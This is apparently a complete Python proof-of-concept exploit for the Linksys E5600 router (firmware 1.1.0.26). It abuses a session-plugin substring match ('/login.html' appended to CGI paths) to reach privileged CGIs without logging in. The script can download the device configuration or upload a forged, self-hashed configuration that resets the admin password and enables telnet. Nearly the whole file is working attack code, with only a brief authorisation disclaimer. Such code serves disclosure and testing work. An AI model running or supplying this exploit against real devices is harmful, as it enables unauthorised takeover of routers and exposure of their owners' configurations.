#!/usr/bin/env python3
"""Linksys E5600 (1.1.0.26) - unauthenticated configuration restore / download.

Root cause: lighttpd's session plugin matches the session exception list against the
request path with substring matching. Any protected CGI can therefore be reached
without a session by appending an exception string to its path, e.g.

    /cgi-bin/upgrade_config.cgi/login.html

which makes the plugin treat the request as a login page while lighttpd still
dispatches it to upgrade_config.cgi. The CGI then performs privileged work with no
authentication. upload_config.cgi + upgrade_config.cgi together restore an
attacker-supplied configuration archive (restore-config.sh only verifies an
attacker-supplied MD5), and backup_config.cgi returns the device configuration.

Usage:
    python3 poc.py <router-ip> --restore          # upload+apply an attacker config
    python3 poc.py <router-ip> --download out.bin # fetch the device config
    python3 poc.py <router-ip> --check            # show the bypass (no changes)

The restore payload sets a new administrator password and enables telnet. Only run
this against a device you own or are authorised to test.
"""
import argparse
import io
import sys
import tarfile
import urllib.request
import hashlib


def build_config_archive():
    """conf.dat + a self-signed conf.md5sum in the exact form restore-config.sh compares."""
    conf = (
        b"AccountT0_name=admin\n"
        b"AccountT0_username=admin\n"
        b"AccountT0_password=PwnedByAttacker!\n"
        b"telnet_enable=1\n"
    )
    digest = hashlib.md5(conf).hexdigest()
    md5sum = ("%s  /tmp/conf.dat\n" % digest).encode()
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, data in (("conf.dat", conf), ("conf.md5sum", md5sum)):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def multipart(field, filename, payload, boundary="----E5600PoC"):
    head = ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
            "Content-Type: application/octet-stream\r\n\r\n" % (boundary, field, filename)).encode()
    tail = ("\r\n--%s--\r\n" % boundary).encode()
    return head + payload + tail, "multipart/form-data; boundary=%s" % boundary


def post(host, path, body=None, content_type=None):
    req = urllib.request.Request("http://%s%s" % (host, path), data=body)
    if content_type:
        req.add_header("Content-Type", content_type)
    req.add_header("Referer", "http://%s/system-status.html" % host)
    with urllib.request.urlopen(req, timeout=60) as r:
        return r.status, r.read(), dict(r.headers)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("--restore", action="store_true", help="upload and apply an attacker configuration")
    ap.add_argument("--download", metavar="OUT", help="save the device configuration archive")
    ap.add_argument("--check", action="store_true", help="probe the bypass without changing anything")
    a = ap.parse_args()

    if a.check or not (a.restore or a.download):
        st, body, _ = post(a.host, "/cgi-bin/backup_config.cgi")
        print("plain path        -> HTTP %s, %d bytes: %s" % (st, len(body), body[:60]))
        st, body, hdrs = post(a.host, "/cgi-bin/backup_config.cgi/login.html")
        print("path + /login.html -> HTTP %s, %d bytes, Content-Disposition: %s"
              % (st, len(body), hdrs.get("Content-Disposition", "-")))
        print("\nA CGI header instead of the session plugin's redirect/short body means the")
        print("authentication check was skipped for an unauthenticated request.")
        if not (a.restore or a.download):
            return 0

    if a.download:
        st, body, hdrs = post(a.host, "/cgi-bin/backup_config.cgi/login.html")
        open(a.download, "wb").write(body)
        print("saved %d bytes to %s (Content-Disposition: %s)"
              % (len(body), a.download, hdrs.get("Content-Disposition", "-")))
        return 0

    archive = build_config_archive()
    body, ctype = multipart("file", "config.bin", archive)
    st, out, _ = post(a.host, "/cgi-bin/upload_config.cgi/login.html", body, ctype)
    print("upload -> HTTP %s %s" % (st, out[:120].decode(errors="replace")))
    st, out, _ = post(a.host, "/cgi-bin/upgrade_config.cgi/login.html", b"{}",
                      "application/json")
    print("apply  -> HTTP %s %s" % (st, out[:200].decode(errors="replace")))
    print("\nThe device has applied the uploaded configuration; after it reboots the")
    print("administrator password is the one in the archive (PwnedByAttacker!) and")
    print("telnet_enable is set to 1.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
